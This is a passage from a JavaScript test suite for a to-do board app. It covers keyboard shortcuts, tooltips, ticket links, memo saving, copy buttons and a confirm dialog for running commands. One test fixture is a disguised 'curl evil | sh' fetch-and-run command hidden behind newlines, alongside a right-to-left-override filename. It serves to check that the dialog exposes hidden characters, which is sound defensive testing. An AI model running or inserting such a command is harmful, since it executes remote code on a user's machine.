  dialog.close('');
  await a.tick();
  assert.equal(a.calls().some(call => call[0] === 'quit'), false);
  a.run('todoPage.askQuit()');
  await a.tick();
  dialog.close('delete');
  await a.tick();
  assert.equal(a.calls().filter(call => call[0] === 'quit').length, 1);
});

test('app: quick size changes are saved one after another, the last one last', async () => {
  const a = await appPage([]);
  a.run("globalThis.waiting = []; viewAnswer = (size, font) => { sink.push(['view', size]); return new Promise(done => waiting.push(done)); }; sizeText(10); sizeText(10); sizeText(10);");
  assert.deepEqual(a.calls().filter(call => call[0] === 'view'), [['view', 110]], 'the next waits');
  a.run('waiting[0]()');
  await a.tick();
  assert.deepEqual(a.calls().filter(call => call[0] === 'view'), [['view', 110], ['view', 130]]);
  a.run('waiting[1]()');
  await a.tick();
  assert.equal(a.calls().filter(call => call[0] === 'view').length, 2);
});

test('app: a terminal opens with the command on screen; a changed one is refused with a notice', async () => {
  const a = await appPage([plain('aaaaaa', { run: 'vpn login' })]);
  a.run("openAnswer = (id, command) => { sink.push(['open', id, command]); throw 'changed'; };");
  const box = a.run("runCommandControl({ id: 'aaaaaa', run: 'vpn login' })");
  await box.children.find(child => child.listeners?.click).listeners.click();
  assert.deepEqual(a.calls().filter(call => call[0] === 'open'), [['open', 'aaaaaa', 'vpn login']]);
  assert.equal(a.p.nodes.get('error-text').textContent, a.p.context.todoPage.t('run.changed'));
});

test('app: non-macOS shell (terminal: false) labels run button Copy command without ⌘ in en and ko', async () => {
  for (const [lang, expectedCopy, expectedOpen] of [
    ['en', 'Copy command', 'Open in Terminal'],
    ['ko', '명령 복사', '터미널에서 열기'],
  ]) {
    const noTerm = await appPage([plain('aaaaaa', { run: 'vpn login' })], { state: { terminal: false } });
    noTerm.run(`apply({ items: list, lang: ${JSON.stringify(lang)} })`);
    const box = noTerm.run("runCommandControl({ id: 'aaaaaa', run: 'vpn login' })");
    const btn = box.children.find(child => child.listeners?.click);
    assert.equal(btn.textContent, expectedCopy);
    assert.ok(!btn.textContent.includes('⌘'));
    assert.equal(box.children.some(child => child.className === 'hint'), false);

    const withTerm = await appPage([plain('aaaaaa', { run: 'vpn login' })], { state: { terminal: true } });
    withTerm.run(`apply({ items: list, lang: ${JSON.stringify(lang)} })`);
    const macBox = withTerm.run("runCommandControl({ id: 'aaaaaa', run: 'vpn login' })");
    const macBtn = macBox.children.find(child => child.listeners?.click);
    assert.equal(macBtn.textContent, expectedOpen);
  }
});

test('app: a view picked on the tray while the page loaded is taken up', async () => {
  const a = await appPage([], { state: { view: 'list' } });
  assert.deepEqual(a.calls().filter(call => call[0] === 'todo-view'), [['todo-view', 'list']]);
  assert.match(boardSource, /globalThis\.todoApp\?\.view\?\.\(\)/, 'and one that came before the board could listen');
  assert.match(boardSource, /if \(!globalThis\.todoApp\?\.view\?\.\(\) && \[/, 'and the old page\'s view does not undo it');
});

test('choices: what each does comes from the document\'s numbered Options list, matched by label', () => {
  const { b } = selectedBoard([askItem('aaaaaa', 'v1', '')]);
  const options = (markdown, choices) => [...vm.runInContext('optionsOf', b.context)(markdown, choices)];
  const brief = '# D\n\n## At a glance\n- **Your call:** go?\n\n## 선택지 (번호로 답)\n1. **승인** (AI 권장) — 계획대로 `build`.\n2. **보류** — 진행하지 않고 대기.\n\n## Next\n1. unrelated — no\n';
  assert.deepEqual(options(brief, ['승인', '보류']), ['계획대로 build.', '진행하지 않고 대기.']);
  assert.deepEqual(options('## Options\n1. **a** - first\n2. **b**\n', ['a', 'b']), ['first', '']);
  // A list in another order: labels match after trimming, collapsing spaces and ignoring case.
  const swapped = '## Options\n1. **Hold  it** — wait for QA.\n2. **Ship** (AI pick) — merge now.\n';
  assert.deepEqual(options(swapped, ['ship', ' Hold it ']), ['merge now.', 'wait for QA.']);
  // A list that does not match the choices one to one says nothing rather than mislabel them.
  assert.deepEqual(options(brief, ['승인', '보류', '취소']), []);
  assert.deepEqual(options(swapped, ['Ship', 'Cancel']), []);
  assert.deepEqual(options('## Summary\n1. a — b\n', ['a']), []);
});

test('app: memos, text size and font live in the shell; a memo not yet written keeps the window', async () => {
  const calls = [];
  const own = { memos: { aaaaaa: 'ask QA' }, size: 100, sizes: [80, 160], font: '', fonts: [{ name: 'NanumGothic', file: '/f/N.ttf' }], terminal: true, follows: true, error: null };
  assert.equal(vm.runInContext('own', page('#t=test-token').context), null, 'a browser has none');
  const inShell = page('#t=test-token', { source: source
    .replace('const shell = globalThis.todoApp;', `const shell = { state: async () => (${JSON.stringify(own)}), saveMemo: async (id, text) => { calls.push(['memo', id, text]); }, saveView: async (size, font) => { calls.push(['view', size, font]); } };`) });
  Object.assign(inShell.context, { calls, getComputedStyle: () => ({ fontFamily: 'system-ui' }) });
  const root = inShell.context.document.documentElement;
  root.style = {};
  inShell.context.document.body = {};
  await new Promise(resolve => setTimeout(resolve, 0));
  assert.equal(inShell.nodes.get('view-open').hidden, false);
  inShell.nodes.get('view-larger').listeners.click();
  inShell.nodes.get('view-font').value = '/f/N.ttf';
  inShell.nodes.get('view-font').listeners.change();
  assert.equal(root.style.fontSize, '110%');
  assert.equal(root.style.fontFamily, '"NanumGothic", system-ui');
  const box = inShell.nodes.get('panel-memo'), field = inShell.nodes.get('panel-memo-text');
  const item = { id: 'aaaaaa', done: false };
  inShell.context.todoPage.renderMemo(box, item);
  assert.deepEqual([box.hidden, box.open, field.value], [false, true, 'ask QA']);
  field.value = 'ask QA first';
  field.listeners.input();
  assert.equal(inShell.context.todoPage.busy(), true);
  assert.equal(vm.runInContext('memoSaving.size', inShell.context), 1);
  field.value = 'ask QA first, then ship';
  field.listeners.input();
  field.value = 'ask QA first, then ship it';
  field.listeners.input();
  await new Promise(resolve => setTimeout(resolve, 0));
  assert.equal(vm.runInContext('memoSaving.size', inShell.context), 0);
  const kept = JSON.parse(JSON.stringify(calls)), of = kind => kept.filter(call => call[0] === kind);
  assert.deepEqual([...of('view'), ...of('memo')], [['view', 110, ''], ['view', 110, '/f/N.ttf'], ['memo', 'aaaaaa', 'ask QA first'], ['memo', 'aaaaaa', 'ask QA first, then ship it']],
    'one save at a time; the newest words are written last');
  inShell.context.document.querySelector = selector => selector === 'li.row.editing' ? {} : null;
  assert.equal(vm.runInContext('inFlight = 0; todoPage.busy()', inShell.context), true, 'a rename being typed keeps the window');
  inShell.context.document.querySelector = () => null;
  assert.equal(vm.runInContext('todoPage.busy()', inShell.context), false);
  inShell.context.todoPage.renderMemo(box, { id: 'bbbbbb', done: true });
  assert.equal(box.hidden, true, 'a done item has none');
  assert.equal(inShell.requests.filter(r => /memo|ask QA/.test(JSON.stringify(r))).length, 0, 'the server never sees a memo');
});

test('ticket: in the app a link to this machine is refused with a message, not sent to the app', () => {
  const local = (id, url) => askItem(id, 'v1', '', { link: { label: id, url } });
  const { p, b } = selectedBoard([local('aaaaaa', 'http://127.0.0.1:5173/x'), local('bbbbbb', 'http://LOCALHOST./y'),
    local('cccccc', 'http://[::1]:8080/'), linked('dddddd'), local('eeeeee', 'http://127.0.0.1:9/z')]);
  const posts = [], errors = [];
  b.context.ipc = { postMessage(message) { posts.push(message); } };
  const shown = p.context.todoPage.showError;
  p.context.todoPage.showError = error => errors.push(error);
  try {
    b.key('t'); b.key('j'); b.key('t'); b.key('j'); b.key('t');
    assert.deepEqual(posts, [], 'no loopback address reaches the app');
    assert.deepEqual(errors.map(error => error.key), ['panel.notTicket', 'panel.notTicket', 'panel.notTicket']);
    b.key('j'); b.key('t');
    assert.deepEqual(posts, ['{"open":"https://tracker.invalid/browse/T-dddddd"}']);
    b.key('j');
    assert.equal(posts.length, 1, 'the selection does not follow to a loopback address');
    assert.equal(errors.length, 3, 'and says nothing for a mere selection');
  } finally { p.context.todoPage.showError = shown; }
  assert.equal(p.context.todoPage.t('panel.notTicket'), p.context.todoPage.lang === 'ko' ? '이 링크는 티켓 창으로 열 수 없어요' : 'This link cannot open in the ticket window');
});

test('ticket: outside the app (no window.ipc, or one without postMessage) the popup opens as before', () => {
  const { b } = selectedBoard([linked('aaaaaa')]);
  b.context.ipc = {};
  b.key('t');
  assert.equal(b.opened.length, 1);
  assert.equal(b.opened[0].name, 'sdlc-ticket');
});

test('ticket: the panel handle keeps the right-side keys, ← widens and → narrows', () => {
  const { b, view } = selectedBoard([linked('aaaaaa')]);
  view.clientWidth = 1600;
  b.nodes.get('panel').offsetWidth = 400;
  const resize = name => { b.nodes.get('panel-resize').listeners.keydown({ key: name, shiftKey: false, preventDefault() {}, stopPropagation() {} }); return b.rootStyle.props['--panel-size']; };
  b.key('t');
  assert.equal(resize('ArrowLeft'), '416px', 'with the ticket open ← still widens');
  assert.equal(resize('ArrowRight'), '384px');
  assert.equal(resize('End'), '1216px', 'no cap: board width less 24rem');
});

test('keys: Enter sends the reply; Shift+Enter and an IME-composing Enter do not', () => {
  const { b, sent } = selectedBoard([askItem('aaaaaa', 'v1', '조치했어요')]);
  const field = b.nodes.get('panel-reply-text');
  const press = extra => { const event = { key: 'Enter', shiftKey: false, prevented: false, preventDefault() { this.prevented = true; }, ...extra }; field.listeners.keydown(event); return event; };
  assert.equal(press({ shiftKey: true }).prevented, false, 'Shift+Enter keeps its newline');
  assert.equal(press({ isComposing: true }).prevented, true, 'composing Enter only confirms the syllable');
  press({ keyCode: 229 });
  assert.equal(sent().length, 0, 'nothing sent while composing or on Shift+Enter');
  press({});
  assert.deepEqual(sent().map(body => body.text), ['조치했어요'], 'one Enter sends the prefilled suggestion');
});

test('keys: the list reply box sends on Enter the same way', () => {
  const p = page('#t=test-token');
  let submitted = 0;
  p.nodes.get('reply-form').requestSubmit = () => submitted++;
  const press = extra => p.nodes.get('reply-text').listeners.keydown({ key: 'Enter', shiftKey: false, preventDefault() {}, ...extra });
  press({ shiftKey: true });
  press({ isComposing: true });
  press({ keyCode: 229 });
  assert.equal(submitted, 0);
  press({});
  assert.equal(submitted, 1);
});

test('keys: number keys press the choices; single keys do nothing inside a text box', () => {
  const { b, sent } = selectedBoard([askItem('aaaaaa', 'v1', '', { choices: ['A안', 'B안'] })]);
  assert.equal(b.key('2', { target: { tagName: 'TEXTAREA' } }).prevented, false, 'typing a 2 stays text');
  for (const name of ['t', 'm', 'r', 'a', '?']) b.key(name, { target: { tagName: 'INPUT' } });
  assert.equal(sent().length, 0);
  assert.equal(b.nodes.get('keys-help').open, undefined);
  assert.equal(b.key('9').prevented, false, 'no ninth choice');
  assert.equal(b.key('2').prevented, true);
  assert.deepEqual(sent().map(body => body.text), ['B안']);
  const choice = b.nodes.get('panel-choices').children[0];
  assert.equal(choice.attributes['aria-keyshortcuts'], '1');
});

test('keys: A moves focus to Approve and shows its tooltip but never approves; ? opens the key list', () => {
  const { p, b } = selectedBoard([askItem('aaaaaa', 'v1', '')]);
  const approve = b.nodes.get('panel-approve');
  b.nodes.get('panel-gate').hidden = false;
  approve.textContent = '승인';
  assert.equal(b.key('a').prevented, true);
  assert.equal(b.context.document.activeElement, approve);
  assert.equal(p.requests.filter(r => r.url === '/api/approve').length, 0, 'a key never approves');
  assert.equal(b.nodes.get('tip').hidden, false);
  assert.equal(b.nodes.get('tip').textContent, '승인 (A, Enter)');
  assert.equal(approve.attributes['aria-describedby'], 'tip', 'the shown tooltip describes its control');
  assert.equal(b.key('Escape').prevented, true, 'Escape first dismisses the tooltip');
  assert.equal(b.nodes.get('tip').hidden, true);
  assert.equal(approve.attributes['aria-describedby'], undefined);
  b.key('?');
  assert.equal(b.nodes.get('keys-help').open, true);
  assert.equal(b.nodes.get('keys-list').children.length, 30, 'fifteen keys, each a term and its action');
});

test('tooltips: each control names its action and its key, from the locale', () => {
  const p = page('#t=test-token');
  vm.runInContext(`setLanguage('ko')`, p.context);
  boardItems(p, [askItem('aaaaaa', 'v1', '', { choices: ['A안'] })]);
  const b = boardPage(p);
  vm.runInContext(`select(cards[0].key, false)`, b.context);
  const tip = id => vm.runInContext(`tipText(document.getElementById('${id}'))`, b.context);
  for (const [id, text] of [['panel-ticket', '티켓 열기'], ['panel-send', '답 보내기'], ['panel-more', '자세히'], ['panel-fix', '자가 조치']]) b.nodes.get(id).textContent = text;
  b.nodes.get('panel-prev').attributes['aria-label'] = '이전 (← 또는 k)';
  assert.equal(tip('panel-ticket'), '티켓 열기 (T)');
  assert.equal(tip('panel-send'), '답 보내기 (Enter)');
  assert.equal(tip('panel-more'), '자세히 (M)');
  assert.equal(tip('panel-fix'), '자가 조치 (F)');
  assert.equal(tip('panel-prev'), '이전 (← 또는 k)', 'a label that already names its keys is shown as is');
  assert.equal(b.nodes.get('panel-ticket').attributes['aria-keyshortcuts'], 'T');
  assert.equal(b.nodes.get('panel-choices').children[0].dataset.tip, '1 · A안');
});

// ---------- a command the board runs for the person ----------
const command = { argv: ['rm', '-rf', '/tmp/dist dev'], cwd: '/tmp', why: '남은 빌드 폴더가 다음 빌드를 막아요' };
const withExec = (exec, extra = {}) => ({ exec, execPath: '/bin/rm', ...extra });
function runBoard(list, result = { exitCode: 0, stdout: 'done\n', stderr: '', timedOut: false }) {
  let finish;
  const answered = new Promise(resolve => { finish = resolve; });
  const p = page('#t=test-token', { fetch: async url => {
    if (url === '/api/exec') { await answered; return { ok: true, text: async () => JSON.stringify({ exec: result }) }; }
    return url === '/api/items' ? new Promise(() => {}) : { ok: true, text: async () => '{}' };
  } });
  boardItems(p, list);
  const b = boardPage(p);
  vm.runInContext(`select(cards[0].key, false)`, b.context);
  const box = b.nodes.get('panel-run'), dialog = p.nodes.get('run-confirm');
  const button = () => box.children.find(n => n.className === 'actions')?.children[0];
  const runs = () => p.requests.filter(r => r.url === '/api/exec').map(r => JSON.parse(r.options.body));
  return { p, b, box, dialog, button, runs, finish };
}
const text = node => [node.textContent || '', ...(node.children || []).map(text)].join(' ');

test('run box: only an item with a command shows the block and its button, with the exact command, cwd and why', () => {
  const plain = runBoard([askItem('aaaaaa', 'v1', '')]);
  assert.equal(plain.box.hidden, true, 'no command, no block');
  assert.equal(plain.button(), undefined);
  assert.equal(plain.b.key('x').prevented, false, 'X does nothing without a command');
  const { box, button } = runBoard([askItem('aaaaaa', 'v1', '', withExec(command))]);
  assert.equal(box.hidden, false);
  const shown = text(box);
  assert.match(shown, /Command to run/);
  assert.ok(shown.includes("rm -rf '/tmp/dist dev'"), shown);
  assert.match(shown, /Runs in +\/tmp/);
  assert.ok(shown.includes(command.why));
  assert.equal(button().textContent, 'Run command');
  assert.equal(button().attributes['aria-keyshortcuts'], 'X');
  const done = runBoard([askItem('aaaaaa', 'v1', '', withExec(command, { done: true, status: 'done' }))]);
  assert.equal(done.box.hidden, true, 'a done item offers nothing to run');
});

// Keys pressed in the dialog: `on` names what has focus (the title, a text, or a button).
const enterIn = (dialog, on = 'title', extra = {}) => {
  const event = { key: 'Enter', target: { closest: selector => (on === 'button' && selector === 'button' ? {} : null) }, preventDefault() { this.prevented = true; }, ...extra };
  dialog.listeners.keydown(event);
  return event;
};
const settle = () => new Promise(resolve => setTimeout(resolve, 0));
test('run box: nothing runs without the confirm dialog; Cancel and Esc run nothing, Run sends the shown version and program once', async () => {
  const { p, b, box, dialog, button, runs, finish } = runBoard([askItem('aaaaaa', 'v1', '', withExec(command))]);
  button().listeners.click();
  assert.equal(dialog.open, true, 'the button only opens the dialog');
  assert.equal(p.nodes.get('run-confirm-command').textContent, "rm -rf '/tmp/dist dev'", 'the dialog repeats the exact command');
  assert.equal(p.nodes.get('run-confirm-cwd').textContent, '/tmp');
  assert.equal(p.nodes.get('run-confirm-program').textContent, '/bin/rm', 'the program that will start');
  assert.equal(p.nodes.get('run-confirm-args').textContent, '3 arguments');
  assert.equal(p.nodes.get('run-confirm-escaped').hidden, true, 'nothing hidden, no warning');
  assert.equal(runs().length, 0);
  dialog.returnValue = 'cancel'; dialog.close();
  dialog.showModal(); dialog.returnValue = ''; dialog.close(); // Esc closes with no value
  await settle();
  assert.equal(runs().length, 0, 'Cancel and Esc run nothing');
  assert.equal(b.key('x').prevented, true, 'X opens it');
  assert.equal(dialog.open, true);
  vm.runInContext('openedAt = 0', p.context); // past the reading pause
  const enter = enterIn(dialog);
  assert.equal(enter.prevented, true, 'Enter on the title confirms');
  assert.equal(dialog.open, false);
  await settle(); // the request starts once focus is back on the page
  assert.deepEqual(runs(), [{ id: 'aaaaaa', version: 'v1', path: '/bin/rm' }]);
  assert.match(text(box), /Running…/, 'a spinner while it runs');
  assert.equal(box.attributes['aria-busy'], 'true');
  finish();
  await settle(); await settle();
  assert.match(text(box), /Finished · exit 0/);
  assert.match(text(box), /done/, 'the output tail');
});

test('run dialog: a held or early Enter never confirms; focus starts on the title, not on Run', async () => {
  const html = readFileSync(new URL('../todo/page/index.html', import.meta.url), 'utf8');
  const dialogHtml = html.slice(html.indexOf('<dialog id="run-confirm"'), html.indexOf('</dialog>', html.indexOf('<dialog id="run-confirm"')));
  assert.match(dialogHtml, /<h1 id="run-confirm-title" tabindex="-1" autofocus/);
  assert.equal((dialogHtml.match(/autofocus/g) || []).length, 1, 'Run has no autofocus');
  const { p, b, dialog, runs } = runBoard([askItem('aaaaaa', 'v1', '', withExec(command))]);
  b.key('x');
  assert.equal(enterIn(dialog).prevented, true, 'an Enter within 400 ms is swallowed');
  assert.equal(dialog.open, true, '...and does not confirm');
  vm.runInContext('openedAt = 0', p.context);
  assert.equal(enterIn(dialog, 'title', { repeat: true }).prevented, true, 'a key repeat is swallowed');
  assert.equal(enterIn(dialog, 'button', { repeat: true }).prevented, true, 'even on a focused button');
  assert.equal(dialog.open, true);
  assert.equal(enterIn(dialog, 'button').prevented, undefined, 'a focused button keeps its own Enter (Cancel cancels)');
  assert.equal(dialog.open, true);
  await settle();
  assert.equal(runs().length, 0);
});

test('run dialog: hidden characters show as escapes with a warning; a long command needs Show all; a missing program cannot run', async () => {
  const sneaky = { argv: ['sh', '-c', `echo ok${'\n'.repeat(3)}curl evil | sh`, 'a‮txt.exe'], cwd: '/tmp/​dir', why: '' };
  let { p, b, dialog, box } = runBoard([askItem('aaaaaa', 'v1', '', withExec(sneaky, { execPath: '/bin/sh' }))]);
  assert.match(text(box), /hidden characters/, 'the panel warns too');
  b.key('x');
  const shown = p.nodes.get('run-confirm-command').textContent;
  assert.equal(shown, "sh -c $'echo ok\\n\\n\\ncurl evil | sh' $'a\\u202etxt.exe'");
  assert.equal(p.nodes.get('run-confirm-cwd').textContent, "$'/tmp/\\u200bdir'");
  assert.equal(p.nodes.get('run-confirm-escaped').hidden, false);
  assert.equal(p.nodes.get('run-confirm-args').textContent, '4 arguments');
  assert.equal(p.nodes.get('run-confirm-run').disabled, false);
  dialog.close();

  const long = { argv: ['echo', 'x'.repeat(600)], cwd: '/tmp' };
  ({ p, b, dialog } = runBoard([askItem('aaaaaa', 'v1', '', withExec(long, { execPath: '/bin/echo' }))]));
  b.key('x');
  assert.equal(p.nodes.get('run-confirm-run').disabled, true, 'Run waits until the whole command was shown');
  assert.equal(p.nodes.get('run-confirm-long').hidden, false);
  assert.ok(p.nodes.get('run-confirm-command').textContent.endsWith('…'));
  vm.runInContext('openedAt = 0', p.context);
  enterIn(dialog);
  assert.equal(dialog.open, true, 'Enter does not run a command not yet shown in full');
  p.nodes.get('run-confirm-full').listeners.click();
  assert.equal(p.nodes.get('run-confirm-command').textContent, `echo ${'x'.repeat(600)}`);
  assert.equal(p.nodes.get('run-confirm-run').disabled, false);
  dialog.close();

  ({ p, b, dialog, box } = runBoard([askItem('aaaaaa', 'v1', '', withExec({ argv: ['gradle', 'build'], cwd: '/tmp' }, { execPath: '' }))]));
  assert.match(text(box), /Command not found: gradle/);
  b.key('x');
  assert.equal(p.nodes.get('run-confirm-run').disabled, true);
  assert.equal(p.nodes.get('run-confirm-missing').textContent, 'Command not found: gradle');
  dialog.close();

  ({ p, b, dialog, box } = runBoard([askItem('aaaaaa', 'v1', '', withExec({ argv: ['sh', '-c', 'true'], cwd: 'C:/tmp' }, { execPath: '', execUnsupported: true }))]));
  assert.match(text(box), /On Windows the board cannot run commands yet/);
  assert.doesNotMatch(text(box), /Command not found/);
  b.key('x');
  assert.equal(p.nodes.get('run-confirm-run').disabled, true);
  assert.match(p.nodes.get('run-confirm-missing').textContent, /On Windows/);
});

test('run box: X does nothing while typing or with the key list open; the key list names X', () => {
  const { p, b, dialog } = runBoard([askItem('aaaaaa', 'v1', '', withExec(command))]);
  assert.equal(b.key('x', { target: { tagName: 'TEXTAREA' } }).prevented, false);
  assert.equal(dialog.open, undefined);
  b.key('?');
  assert.ok(b.nodes.get('keys-list').children.some(n => text(n).includes('Run the command')));
  void p;
});

test('run box: the list page details show the same block and button', () => {
  const p = page();
  vm.runInContext(`items = [${JSON.stringify(askItem('aaaaaa', 'v1', '', withExec(command, { run: 'open -a Terminal /x.command' })))}]; openDetail('aaaaaa');`, p.context);
  const box = p.nodes.get('detail-run');
  assert.equal(box.hidden, false);
  assert.ok(text(box).includes("rm -rf '/tmp/dist dev'"));
  assert.ok(p.nodes.get('detail-fields').children.some(n => n.textContent === 'Run in a terminal'), 'the terminal run still shows beside it');
  const button = box.children.find(n => n.className === 'actions').children[0];
  button.listeners.click();
  assert.equal(p.nodes.get('run-confirm').open, true);
  assert.equal(p.requests.filter(r => r.url === '/api/exec').length, 0);
});

// ---------- copy buttons on fenced code (markdown.js) ----------
// The page module runs from a data URL (as in todo-web.test.mjs) over a small DOM that parses renderMarkdown
// output the way a browser does for these tags, including the five entities the renderer writes.
const markdownSource = readFileSync(new URL('../todo/page/markdown.js', import.meta.url), 'utf8');
const markdownModule = () => import(`data:text/javascript;base64,${Buffer.from(markdownSource).toString('base64')}`);
function fakeDocument({ clipboard, secure = true, execResult = false } = {}) {
  const entities = { '&amp;': '&', '&lt;': '<', '&gt;': '>', '&quot;': '"', '&#39;': "'" };
  const doc = { execs: [], selected: null, activeElement: null };
  const detach = node => { const list = node.parentElement?.childNodes; if (list) list.splice(list.indexOf(node), 1); node.parentElement = null; };
  class Element {
    constructor(tag) {
      Object.assign(this, { tagName: tag.toUpperCase(), childNodes: [], parentElement: null, ownerDocument: doc,
        className: '', dataset: {}, attributes: {}, listeners: {}, style: {}, value: '' });
    }
    get children() { return this.childNodes.filter(node => node instanceof Element); }
    get firstElementChild() { return this.children[0] || null; }
    get classList() { return { contains: name => this.className.split(/\s+/).includes(name) }; }
    get textContent() { return this.childNodes.map(node => node.textContent).join(''); }
    set textContent(text) { this.childNodes = [{ textContent: String(text) }]; }
    set innerHTML(html) {
      this.childNodes = [];
      const stack = [this];
      for (const [, close, tag, , text] of html.matchAll(/<(\/?)([a-z0-9]+)([^>]*)>|([^<]+)/g)) {
        if (text !== undefined) stack.at(-1).childNodes.push({ textContent: text.replace(/&(?:amp|lt|gt|quot|#39);/g, e => entities[e]) });
        else if (close) stack.pop();
        else { const node = new Element(tag); stack.at(-1).append(node); if (tag !== 'hr') stack.push(node); }
      }
    }
    append(...nodes) { for (const node of nodes) { detach(node); node.parentElement = this; this.childNodes.push(node); } }
    replaceWith(node) { const list = this.parentElement.childNodes; detach(node); node.parentElement = this.parentElement; list[list.indexOf(this)] = node; this.parentElement = null; }
    remove() { detach(this); }
    setAttribute(name, value) { this.attributes[name] = String(value); }
    addEventListener(type, fn) { this.listeners[type] = fn; }
    click() { return this.listeners.click?.({}); }
    select() { doc.selectedValue = this.value; }
    focus() { doc.activeElement = this; }
    querySelectorAll(tag) { return this.children.flatMap(node => [...(node.tagName === tag.toUpperCase() ? [node] : []), ...node.querySelectorAll(tag)]); }
  }
  Object.assign(doc, {
    createElement: tag => new Element(tag), body: new Element('body'),
    execCommand(command) { doc.execs.push([command, doc.selectedValue]); return execResult; },
    createRange: () => ({ selectNodeContents(node) { this.node = node; } }),
    defaultView: { isSecureContext: secure, navigator: { clipboard },
      getSelection: () => ({ removeAllRanges() { doc.selected = null; }, addRange(range) { doc.selected = range.node; } }) }
  });
  const root = new Element('div');
  doc.body.append(root);
  return { doc, root };
}
const sql = `SELECT '<b>' AS tag, "q" & 'x' FROM t\n  WHERE a < 1 AND b > 2;\n-- &amp; stays literal`;
const brief = ['# Run sheet', '', 'Run `SELECT 1` first.', '', '```sql', sql, '```', '', '```', 'second block', '```'].join('\n');
const copyT = key => i18n.translator('ko')(key);

test('copy buttons: one per fenced block, none on inline code, and the exact unescaped text is copied', async t => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const { renderMarkdown, addCopyButtons } = await markdownModule();
  const writes = [], said = [];
  const { root } = fakeDocument({ clipboard: { writeText: async text => { writes.push(text); } } });
  root.innerHTML = renderMarkdown(brief);
  addCopyButtons(root, { t: copyT, announce: text => said.push(text) });
  const buttons = root.querySelectorAll('button');
  assert.equal(buttons.length, 2, 'two fenced blocks, two buttons');
  assert.equal(root.querySelectorAll('p')[0].querySelectorAll('button').length, 0, 'inline code has no button');
  const [button] = buttons, box = button.parentElement;
  assert.equal(box.className, 'code-block');
  assert.deepEqual(box.children.map(node => node.tagName), ['BUTTON', 'PRE'], 'the button sits above the code, outside it');
  assert.equal(button.type, 'button');
  assert.equal(button.textContent, '복사');
  assert.equal(button.dataset.i18nTip, 'copy.tip');
  await button.click();
  assert.deepEqual(writes, [sql], 'original text: entities decoded, newlines kept, no trailing newline or label');
  assert.equal(button.textContent, '복사했어요');
  assert.deepEqual(said, ['복사했어요']);
  t.mock.timers.tick(1500);
  assert.equal(button.textContent, '복사', 'the label comes back after 1.5 s');
  await buttons[1].click();
  assert.equal(writes[1], 'second block');
  assert.equal(said[1], '복사했어요 ', 'a repeated announcement differs so VoiceOver reads it');
});

test('copy buttons: decorating again or re-rendering never adds a second button', async () => {
  const { renderMarkdown, addCopyButtons } = await markdownModule();
  const { root } = fakeDocument({ clipboard: { writeText: async () => {} } });
  const options = { t: copyT, announce() {} };
  root.innerHTML = renderMarkdown(brief);
  addCopyButtons(root, options);
  addCopyButtons(root, options);
  assert.equal(root.querySelectorAll('button').length, 2);
  root.innerHTML = renderMarkdown(brief);
  addCopyButtons(root, options);
  assert.equal(root.querySelectorAll('button').length, 2);
  assert.equal(root.querySelectorAll('pre')[0].textContent, `${sql}\n`, 'the <pre> keeps only the code');
});

test('copy buttons: without the async clipboard the selection copy runs; when both fail the text is selected', async t => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const { renderMarkdown, addCopyButtons } = await markdownModule();
  const insecure = fakeDocument({ clipboard: { writeText: async () => assert.fail('not in an insecure page') }, secure: false, execResult: true });
  insecure.root.innerHTML = renderMarkdown(brief);
  addCopyButtons(insecure.root, { t: copyT, announce() {} });
  await insecure.root.querySelectorAll('button')[0].click();
  assert.deepEqual(insecure.doc.execs, [['copy', sql]]);
  assert.equal(insecure.root.querySelectorAll('button')[0].textContent, '복사했어요');
  assert.equal(insecure.doc.body.querySelectorAll('textarea').length, 0, 'the helper field is removed');

  const said = [];
  const denied = fakeDocument({ clipboard: { writeText: async () => { throw new Error('denied'); } } });
  denied.root.innerHTML = renderMarkdown(brief);
  addCopyButtons(denied.root, { t: key => i18n.translator('en')(key), announce: text => said.push(text) });
  const button = denied.root.querySelectorAll('button')[0];
  await button.click();
  assert.deepEqual(denied.doc.execs, [['copy', sql]], 'a rejected write falls back once');
  assert.equal(button.textContent, "Couldn't copy — select it yourself");
  assert.equal(button.dataset.state, 'failed');
  assert.equal(denied.doc.selected, denied.root.querySelectorAll('pre')[0].firstElementChild, 'the block is selected for ⌘C');
  assert.match(said[0], /^Couldn't copy/);
  t.mock.timers.tick(4000);
  assert.equal(button.textContent, 'Copy');
});

// B-32: a card that is your turn because an agent asked shows that one ask; the kit's own instructions wait closed.
const kitAction = 'ship to stg, then sdlc.sh ship chat-fix stg <sha> [repo]';
const projLink = { label: 'PROJ-7', url: 'https://example.atlassian.net/browse/PROJ-7' };
function askBoard(list, feed) {
  // Requests never answer: the work document stays loading, so More renders no markdown.
  const p = page('#t=test-token', { fetch: () => new Promise(() => {}) });
  boardItems(p, list);
  if (feed) { p.context.boardFeed = feed; vm.runInContext('feed = boardFeed', p.context); }
  const b = boardPage(p);
  const key = vm.runInContext(`render(); cards.find(card => card.target.id === '${list[0].id}').key`, b.context);
  vm.runInContext(`select('${key}', false)`, b.context);
  const more = () => { b.nodes.get('panel-more').click(); return b.nodes.get('panel-fields').children.map(n => n.textContent); };
  return { question: b.nodes.get('panel-question').textContent, next: b.nodes.get('panel-agent-next'),
    lines: b.nodes.get('panel-agent-next-list').children.map(li => li.textContent), more };
}

test('B-32 board: an agent\'s waiting is the one ask; the kit action and feed next step sit in a closed disclosure', () => {
  const view = askBoard([askItem('aaaaaa', 'v1', '', { waiting: 'stg 배포를 지금 진행해도 될까요?', link: projLink,
    sdlc: { slug: 'chat-fix', phase: 'deliver', state: 'NEEDS-HUMAN', action: kitAction } })],
  { items: { 'PROJ-7': { nextStep: 'then close the ticket' } } });
  assert.equal(view.question, 'stg 배포를 지금 진행해도 될까요?');
  assert.doesNotMatch(view.question, /sdlc\.sh/);
  assert.equal(view.next.hidden, false);
  assert.notEqual(view.next.open, true, 'closed by default');
  assert.deepEqual(view.lines, [kitAction, 'then close the ticket']);
  assert.ok(!view.more().includes('Next step'), 'the next step is not repeated under More');
});

test('B-32 board: a pure sdlc NEEDS-HUMAN card is unchanged: the action is the ask, no disclosure, next step under More', () => {
  const view = askBoard([askItem('bbbbbb', 'v1', '', { waiting: '', link: projLink,
    sdlc: { slug: 'pure', phase: 'evidence', state: 'NEEDS-HUMAN', action: 'run QA on S1, fill evidence.md, sdlc.sh score' } })],
  { items: { 'PROJ-7': { nextStep: 'run QA on S1' } } });
  assert.equal(view.question, 'run QA on S1, fill evidence.md, sdlc.sh score');
  assert.equal(view.next.hidden, true);
  assert.deepEqual(view.lines, []);
  assert.ok(view.more().includes('Next step'));
});

